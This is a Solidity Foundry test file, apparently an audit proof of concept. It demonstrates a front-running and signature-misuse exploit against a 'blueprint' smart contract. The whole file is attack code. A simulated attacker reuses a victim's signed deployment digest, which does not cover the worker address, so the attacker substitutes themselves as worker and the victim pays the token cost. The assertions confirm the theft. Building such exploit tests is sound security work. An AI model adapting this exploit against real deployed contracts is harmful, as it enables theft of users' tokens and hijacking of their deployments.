// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L05_r2 is ExhibitHarness {
    uint256 private constant COST = 100e18;
    uint256 private constant FUND = 1000e18;
    uint256 private constant PK = 0xA11CE;

    bytes32 private constant PROJECT_ID = bytes32(uint256(0x1234));
    string private constant PROPOSAL = "base64Proposal";
    string private constant SERVER = "app.crestal.network";

    function exploit() internal override {
        address victim = vm.addr(PK);
        address attacker = address(0xBEEF);

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _setupPayment();
        _fundAndApprove(victim);

        // Register AFTER funding so the harness snapshot captures the full balance.
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes memory sig = _sign();
        uint256 beforeVictim = mockToken.balanceOf(victim);

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            PROJECT_ID, PROPOSAL, attacker, SERVER, address(mockToken), sig
        );

        uint256 afterVictim = mockToken.balanceOf(victim);
        assertEq(beforeVictim - afterVictim, COST, "victim did not pay attacker-chosen cost");

        (, address worker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(worker, attacker, "attacker did not substitute worker");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundAndApprove(address victim) private {
        mockToken.mint(victim, FUND);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJECT_ID, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
